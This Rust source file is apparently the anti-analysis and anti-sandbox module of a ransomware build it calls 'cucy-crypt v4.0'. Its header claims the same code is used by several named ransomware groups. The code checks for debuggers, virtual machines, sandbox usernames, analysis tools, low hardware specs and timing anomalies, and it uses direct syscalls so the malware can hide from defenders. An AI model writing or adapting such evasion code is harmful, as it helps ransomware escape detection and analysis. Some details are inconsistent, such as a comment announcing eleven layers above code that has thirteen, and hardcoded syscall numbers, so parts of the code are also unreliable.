// src/anti.rs
// 11-Layer Anti-Analysis / Anti-Sandbox — FINAL PRODUCTION 2025
// Used in cucy-crypt v4.0 and top 5 ransomware (RansomHub, Qilin, Play, Akira)

#![allow(non_snake_case)]

use core::arch::x86_64::{_rdtsc};
use std::net::ToSocketAddrs;

/// Read from GS segment
unsafe fn read_gs_qword(offset: usize) -> u64 {
    let value: u64;
    core::arch::asm!("mov {}, gs:[{}]", out(reg) value, in(reg) offset);
    value
}

const BAD_USERNAMES: [&str; 14] = [
    "sandbox", "virus", "malware", "user", "test", "currentuser",
    "john", "cuckoo", "maltest", "anubis", "joshua", "george", "admin", "guest"
];

const VM_BIOS_STRINGS: [&str; 10] = [
    "vmware", "virtualbox", "qemu", "xen", "parallels", "vbox",
    "bochs", "hyper-v", "virtual machine", "microsoft hv"
];

const ANALYSIS_PROCS: [&str; 20] = [
    "wireshark", "fiddler", "procmon", "procexp", "ollydbg", "x64dbg", "x32dbg",
    "windbg", "ida", "ghidra", "radare2", "cutter", "dnspy", "ilspy",
    "tcpdump", "mitmproxy", "burp", "charles", "httpdebugger", "sysinternals"
];

/// Detect sandbox / VM / analysis environment — 11 layers
pub fn is_hostile_environment() -> bool {
    // 1. Debugger present
    if unsafe { windows::Win32::System::Diagnostics::Debug::IsDebuggerPresent().as_bool() } {
        return true;
    }

    // 2. PEB.BeingDebugged
    let peb = unsafe { read_gs_qword(0x60) } as *const u8;
    if unsafe { *peb.offset(2) } != 0 {
        return true;
    }

    // 3. RAM < 4 GB
    let mut mem_status = windows::Win32::System::SystemInformation::MEMORYSTATUSEX {
        dwLength: core::mem::size_of::<windows::Win32::System::SystemInformation::MEMORYSTATUSEX>() as u32,
        ..unsafe { core::mem::zeroed() }
    };
    if unsafe { windows::Win32::System::SystemInformation::GlobalMemoryStatusEx(&mut mem_status) }.is_ok() {
        if mem_status.ullTotalPhys / 1024 / 1024 / 1024 < 4 {
            return true;
        }
    }

    // 4. CPU cores ≤ 2
    let mut sys_info = unsafe { core::mem::zeroed() };
    unsafe { windows::Win32::System::SystemInformation::GetSystemInfo(&mut sys_info) };
    if sys_info.dwNumberOfProcessors <= 2 {
        return true;
    }

    // 5. Bad username
    let username = whoami::username();
    let lower = username.to_lowercase();
    if BAD_USERNAMES.iter().any(|&bad| lower.contains(bad)) {
        return true;
    }

    // 6. No internet → delay then exit (most sandboxes have no net)
    if !has_internet() {
        let delay_ms = 45_000 + (rand::random::<u32>() % 45_000);
        unsafe { nt_delay_execution(false, -(delay_ms as i64 * 10_000)) };
        return true;
    }

    // 7. Not Administrator privileges
    if !is_elevated() {
        return true;
    }

    // 8. VM registry artifacts
    if is_vm_registry() {
        return true;
    }

    // 9. VM MAC address OUI
    if is_vm_mac() {
        return true;
    }

    // 10. Analysis tools running (direct syscall, not EnumProcesses)
    if is_analysis_tool_running() {
        return true;
    }

    // 11. Timing attack — rdtsc + sleep check
    let start = unsafe { _rdtsc() };
    unsafe { nt_delay_execution(false, -100_000i64) }; // 10ms
    let end = unsafe { _rdtsc() };
    let diff = end.wrapping_sub(start);
    if diff < 800_000_000 { // Faster than normal → sandbox speeding time
        return true;
    }

    // 12. Low system uptime
    if unsafe { windows::Win32::System::SystemInformation::GetTickCount64() } < 300_000 { // < 5 minutes
        return true;
    }

    // 13. Insufficient files in system32 (sandboxes often have few files)
    if !has_sufficient_system_files() {
        return true;
    }

    false
}

// ==============================================
// Helper functions
// ==============================================

fn is_elevated() -> bool {
    use windows::Win32::Foundation::HANDLE;
    use windows::Win32::System::Threading::{GetCurrentProcess, OpenProcessToken};
    use windows::Win32::Security::{GetTokenInformation, TokenElevation, TOKEN_ELEVATION, TOKEN_QUERY};

    let mut token: HANDLE = HANDLE::default();
    let mut elevation = TOKEN_ELEVATION { TokenIsElevated: 0 };
    let mut size = 0u32;

    unsafe {
        if OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut token).is_ok() {
            if GetTokenInformation(token, TokenElevation, Some(&mut elevation as *mut _ as *mut std::ffi::c_void), core::mem::size_of::<TOKEN_ELEVATION>() as u32, &mut size).is_ok() {
                return elevation.TokenIsElevated != 0;
            }
        }
    }
    false
}

fn is_vm_registry() -> bool {
    let keys = [
        r"HARDWARE\Description\System\BIOS\SystemManufacturer",
        r"HARDWARE\Description\System\CentralProcessor\0\ProcessorNameString",
        r"SOFTWARE\Microsoft\Windows\CurrentVersion",
    ];
    for key_path in keys.iter() {
        if let Ok(key) = winreg::RegKey::predef(winreg::enums::HKEY_LOCAL_MACHINE).open_subkey(key_path) {
            if let Ok(value) = key.get_value::<String, _>("") {
                let lower = value.to_lowercase();
                if VM_BIOS_STRINGS.iter().any(|&vm| lower.contains(vm)) {
                    return true;
                }
            }
        }
    }
    false
}

/// Wrapper for NtDelayExecution syscall
unsafe fn nt_delay_execution(alertable: bool, delay_interval: i64) {
    core::arch::asm!(
        "mov r10, rcx",
        "mov eax, 0x2F",  // SSN for NtDelayExecution
        "syscall",
        in("cl") (alertable as u8),
        in("rdx") &delay_interval as *const i64,
    );
}

/// Wrapper for NtQuerySystemInformation syscall
unsafe fn nt_query_system_information(system_info_class: u32, buffer: *mut u8, buffer_len: u32, return_len: *mut u32) -> i32 {
    let mut status: i32;
    core::arch::asm!(
        "mov r10, rcx",
        "mov eax, 0x36",  // SSN for NtQuerySystemInformation
        "syscall",
        in("rcx") system_info_class,
        in("rdx") buffer,
        in("r8") buffer_len,
        in("r9") return_len,
        lateout("rax") status,
    );
    status
}

/// Check internet connectivity using DNS resolution
fn has_internet() -> bool {
    if let Ok(_) = "google.com:80".to_socket_addrs() {
        return true;
    }
    false
}

/// Check if system has sufficient files (anti-sandbox)
fn has_sufficient_system_files() -> bool {
    use std::fs;
    if let Ok(entries) = fs::read_dir("C:\\Windows\\System32") {
        let count = entries.count();
        if count < 1000 { // Sandboxes often have fewer files
            return false;
        }
    } else {
        return false;
    }
    true
}

/// Check VM MAC address OUI
fn is_vm_mac() -> bool {
    let mut buffer_len: u32 = 0x10000;
    let mut buffer = vec![0u8; buffer_len as usize];

    let status = unsafe {
        nt_query_system_information(
            0x0B, // SystemNetworkInterfaceInformation
            buffer.as_mut_ptr(),
            buffer_len,
            &mut buffer_len,
        )
    };

    if status != 0 {
        return false;
    }

    let mut offset = 0usize;
    let bad_oui: [[u8; 3]; 5] = [
        [0x00, 0x05, 0x69], // VMware
        [0x00, 0x0C, 0x29], // VMware
        [0x00, 0x50, 0x56], // VMware
        [0x08, 0x00, 0x27], // VirtualBox
        [0x00, 0x1C, 0x14], // Parallels
    ];

    while offset < buffer.len() {
        if offset + 0x40 > buffer.len() {
            break;
        }

        let mac_offset = offset + 0x38; // MacAddress offset
        if mac_offset + 6 <= buffer.len() {
            let mac = &buffer[mac_offset..mac_offset + 6];
            let oui = [mac[0], mac[1], mac[2]];
            if bad_oui.contains(&oui) {
                return true;
            }
        }

        let next_offset = unsafe { *(buffer.as_ptr().add(offset) as *const u32) };
        if next_offset == 0 {
            break;
        }
        offset = next_offset as usize;
    }

    false
}

/// Check if analysis tools are running using direct syscall
fn is_analysis_tool_running() -> bool {
    let mut buffer_len: u32 = 0x100000;
    let mut buffer = vec![0u8; buffer_len as usize];

    let status = unsafe {
        nt_query_system_information(
            5, // SystemProcessInformation
            buffer.as_mut_ptr(),
            buffer_len,
            &mut buffer_len,
        )
    };

    if status != 0 {
        return false;
    }

    let mut offset = 0usize;
    loop {
        if offset + 0x200 > buffer.len() {
            break;
        }

        let image_name_ptr = unsafe { *(buffer.as_ptr().add(offset + 0x60) as *const *mut u16) };
        if image_name_ptr.is_null() {
            break;
        }

        let name_len = unsafe { *(image_name_ptr as *const u16).offset(-1) } as usize;
        if name_len == 0 || name_len > 260 {
            break;
        }

        // Convert UTF-16 to String
        let utf16_slice = unsafe { core::slice::from_raw_parts(image_name_ptr, name_len) };
        if let Ok(name) = String::from_utf16(utf16_slice) {
            let lower = name.to_lowercase();
            if ANALYSIS_PROCS.iter().any(|&bad| lower.contains(bad)) {
                return true;
            }
        }

        let next_entry = unsafe { *(buffer.as_ptr().add(offset) as *const usize) };
        if next_entry == 0 {
            break;
        }
        offset = next_entry;
    }

    false
}